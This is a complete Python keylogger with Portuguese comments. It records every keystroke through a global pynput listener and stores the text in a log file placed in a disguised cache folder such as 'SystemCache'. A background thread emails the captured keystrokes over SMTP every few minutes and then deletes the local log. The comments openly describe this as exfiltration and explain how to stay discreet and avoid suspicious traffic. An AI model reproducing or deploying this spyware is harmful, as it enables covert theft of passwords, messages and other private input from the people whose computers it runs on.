# =============================================================================
#
#   export KL_SMTP_HOST="smtp.gmail.com"
#   export KL_SMTP_PORT="465"
#   export KL_SMTP_USER="seu@gmail.com"
#   export KL_SMTP_PASS="senha-de-app-16-chars"
#   export KL_SMTP_TO="destino@gmail.com"
#   export KL_INTERVAL_MIN="5"        # envia a cada 5 minutos
#
# =============================================================================

import os
import ssl
import sys
import time
import smtplib
import platform
import threading
from email.message import EmailMessage
from datetime import datetime
from pathlib import Path

from pynput import keyboard


# -----------------------------------------------------------------------------
# 1) CONFIGURAÇÃO (tudo via variável de ambiente)
# -----------------------------------------------------------------------------
SMTP_HOST = os.getenv("KL_SMTP_HOST", "smtp.gmail.com")
SMTP_PORT = int(os.getenv("KL_SMTP_PORT", "465"))
SMTP_USER = os.getenv("KL_SMTP_USER", "xxx.xxx@gmail.com")
SMTP_PASS = os.getenv("KL_SMTP_PASS", "xxxx xxxx xxxx xxxx")
SMTP_TO   = os.getenv("KL_SMTP_TO", "xxx.xxx@gmail.com")
 # envia a cada 1 minutos
INTERVALO_MIN = int(os.getenv("KL_INTERVAL_MIN", "1"))

# Marcador usado para "carimbar" o assunto do e-mail e facilitar filtragem.
HOSTNAME = platform.node() or "host-desconhecido"


# -----------------------------------------------------------------------------
# 2) CAMINHO DO LOG (discreto, adequado ao SO)
# -----------------------------------------------------------------------------
def caminho_log() -> Path:

    sistema = platform.system()
    if sistema == "Windows":
        base = Path(os.getenv("APPDATA", Path.home())) / "SystemCache"
    elif sistema == "Darwin":
        base = Path.home() / "Library" / "Caches"
    else:
        base = Path.home() / ".cache"

    base.mkdir(parents=True, exist_ok=True)   # cria silenciosamente
    return base / "keylog.txt"


LOG_PATH = caminho_log()


# -----------------------------------------------------------------------------
# 3) MAPEAMENTO DE TECLAS ESPECIAIS
# -----------------------------------------------------------------------------
# Teclas como SHIFT/ENTER não têm `.char` (disparam AttributeError).
# Mapeamos para texto legível no log.
TECLAS_ESPECIAIS = {
    keyboard.Key.space: " ",
    keyboard.Key.enter: "\n[ENTER]\n",
    keyboard.Key.tab: "\t",
    keyboard.Key.backspace: "[BACKSPACE]",
    keyboard.Key.shift: "[SHIFT]",
    keyboard.Key.shift_r: "[SHIFT_R]",
    keyboard.Key.ctrl_l: "[CTRL]",
    keyboard.Key.ctrl_r: "[CTRL_R]",
    keyboard.Key.alt_l: "[ALT]",
    keyboard.Key.alt_r: "[ALT_R]",
    keyboard.Key.esc: "[ESC]",
    keyboard.Key.caps_lock: "[CAPS_LOCK]",
    keyboard.Key.delete: "[DELETE]",
    keyboard.Key.up: "[UP]",
    keyboard.Key.down: "[DOWN]",
    keyboard.Key.left: "[LEFT]",
    keyboard.Key.right: "[RIGHT]",
}


def formatar_tecla(key) -> str:
    """Converte um objeto Key do pynput em string legível."""
    if key in TECLAS_ESPECIAIS:
        return TECLAS_ESPECIAIS[key]
    if hasattr(key, "char"):
        return key.char
    return f"[{key}]"


# -----------------------------------------------------------------------------
# 4) CLASSE PRINCIPAL
# -----------------------------------------------------------------------------
class Keylogger:
    def __init__(self):
        # Buffer em memória. Evita I/O a cada tecla (mais rápido e discreto).
        self.buffer: list[str] = []

        # Lock para evitar condição de corrida entre captura e flush/exfil.
        self._lock = threading.Lock()

        # Flag para encerrar a thread de exfiltração de forma limpa.
        self._parar = threading.Event()

        # Cabeçalho de sessão no log.
        self._escrever_cabecalho()

    # ------------------------------------------------------------------ #
    # 4.1) Log local
    # ------------------------------------------------------------------ #
    def _escrever_cabecalho(self):
        """Adiciona um marcador de sessão ao arquivo (data/hora)."""
        try:
            with open(LOG_PATH, "a", encoding="utf-8") as f:
                f.write(
                    f"\n\n===== SESSÃO INICIADA "
                    f"{datetime.now():%Y-%m-%d %H:%M:%S} =====\n"
                )
        except Exception:
            # Nunca deixar falha de I/O derrubar o processo.
            pass

    # ------------------------------------------------------------------ #
    # 4.2) Captura de teclas
    # ------------------------------------------------------------------ #
    def on_press(self, key):
        """
        Callback chamado a cada tecla pressionada.
        Apenas acumula no buffer; o flush é feito pelo exfiltrator.
        """
        try:
            texto = formatar_tecla(key)
        except Exception:
            return

        with self._lock:
            self.buffer.append(texto)

    # ------------------------------------------------------------------ #
    # 4.3) Flush: buffer em memória -> arquivo local
    # ------------------------------------------------------------------ #
    def _flush_para_disco(self):
        """
        Move o conteúdo do buffer para o arquivo de log.
        Usa lock para garantir que ninguém leia o buffer no meio.
        """
        with self._lock:
            if not self.buffer:
                return
            dados = "".join(self.buffer)
            self.buffer.clear()

        try:
            with open(LOG_PATH, "a", encoding="utf-8") as f:
                f.write(dados)
        except Exception:
            # Se falhar escrita, recoloca no buffer para tentar depois.
            with self._lock:
                self.buffer.insert(0, dados)

    # ------------------------------------------------------------------ #
    # 4.4) Exfiltração: arquivo local -> e-mail
    # ------------------------------------------------------------------ #
    def _enviar_email(self, conteudo: str) -> bool:
        """
        Envia `conteudo` por e-mail via SMTP sobre TLS.
        Retorna True em sucesso, False em falha.

        Detalhes importantes:
        - Usa SMTP_SSL (porta 465) ou starttls (porta 587). Nunca em claro.
        - Assunto carrega hostname + timestamp para facilitar triagem.
        - Corpo é texto simples; em produção poderia ser anexo .txt.
        - Senha vem de variável de ambiente (nunca hardcoded).
        """
        if not (SMTP_USER and SMTP_PASS and SMTP_TO):
            # Configuração incompleta: não tenta enviar, evita vazar erro.
            return False

        msg = EmailMessage()
        msg["Subject"] = f"[KL] {HOSTNAME} {datetime.now():%Y-%m-%d %H:%M:%S}"
        msg["From"] = SMTP_USER
        msg["To"] = SMTP_TO
        msg.set_content(conteudo)

        try:
            # Porta 465 => SSL direto; 587 => STARTTLS.
            if SMTP_PORT == 465:
                context = ssl.create_default_context()
                with smtplib.SMTP_SSL(SMTP_HOST, SMTP_PORT, context=context, timeout=30) as s:
                    s.login(SMTP_USER, SMTP_PASS)
                    s.send_message(msg)
            else:
                with smtplib.SMTP(SMTP_HOST, SMTP_PORT, timeout=30) as s:
                    s.starttls(context=ssl.create_default_context())
                    s.login(SMTP_USER, SMTP_PASS)
                    s.send_message(msg)
            return True
        except Exception:
            # Falha de rede/SMTP: silenciosa. Próximo ciclo tenta de novo.
            return False

    # ------------------------------------------------------------------ #
    # 4.5) Ciclo de exfiltração (roda em thread própria)
    # ------------------------------------------------------------------ #
    def _loop_exfiltracao(self):
        """
        Thread que, a cada INTERVALO_MIN minutos:
          1. faz flush do buffer para o arquivo
          2. lê o arquivo
          3. envia por e-mail
          4. se enviou com sucesso, APAGA o arquivo (higiene)
        """
        # Espera inicial antes do primeiro envio — evita enviar log vazio
        # logo no boot e evita tráfego suspeito imediato.
        self._parar.wait(INTERVALO_MIN * 60)

        while not self._parar.is_set():
            # 1) buffer -> disco
            self._flush_para_disco()

            # 2) lê o arquivo (se existir)
            conteudo = ""
            try:
                if LOG_PATH.exists():
                    conteudo = LOG_PATH.read_text(encoding="utf-8", errors="ignore")
            except Exception:
                conteudo = ""

            # 3) envia se houver conteúdo relevante
            # (ignora se só tem cabeçalho de sessão sem teclas)
            if conteudo.strip() and self._enviar_email(conteudo):
                # 4) apaga o arquivo após envio bem-sucedido.
                # Se o envio falhar, mantém o arquivo para a próxima tentativa.
                try:
                    LOG_PATH.unlink()
                except Exception:
                    pass

            # Aguarda próximo ciclo. `wait` retorna imediatamente se
            # `_parar` for setado (permite encerrar rápido).
            self._parar.wait(INTERVALO_MIN * 60)

    # ------------------------------------------------------------------ #
    # 4.6) Início
    # ------------------------------------------------------------------ #
    def iniciar(self):
        """
        Sobe duas threads:
          - Listener global de teclado (pynput)
          - Loop de exfiltração
        Bloqueia até o listener parar (Ctrl+C ou fim de sessão).
        """
        # Thread do exfiltrator (daemon=True: morre junto com o processo)
        t_exfil = threading.Thread(target=self._loop_exfiltracao, daemon=True)
        t_exfil.start()

        # Listener global de teclado
        try:
            with keyboard.Listener(on_press=self.on_press) as listener:
                listener.join()
        except KeyboardInterrupt:
            pass
        finally:
            # Ao encerrar: sinaliza a thread e faz flush final.
            self._parar.set()
            self._flush_para_disco()


# -----------------------------------------------------------------------------
# 5) PONTO DE ENTRADA
# -----------------------------------------------------------------------------
if __name__ == "__main__":
    Keylogger().iniciar()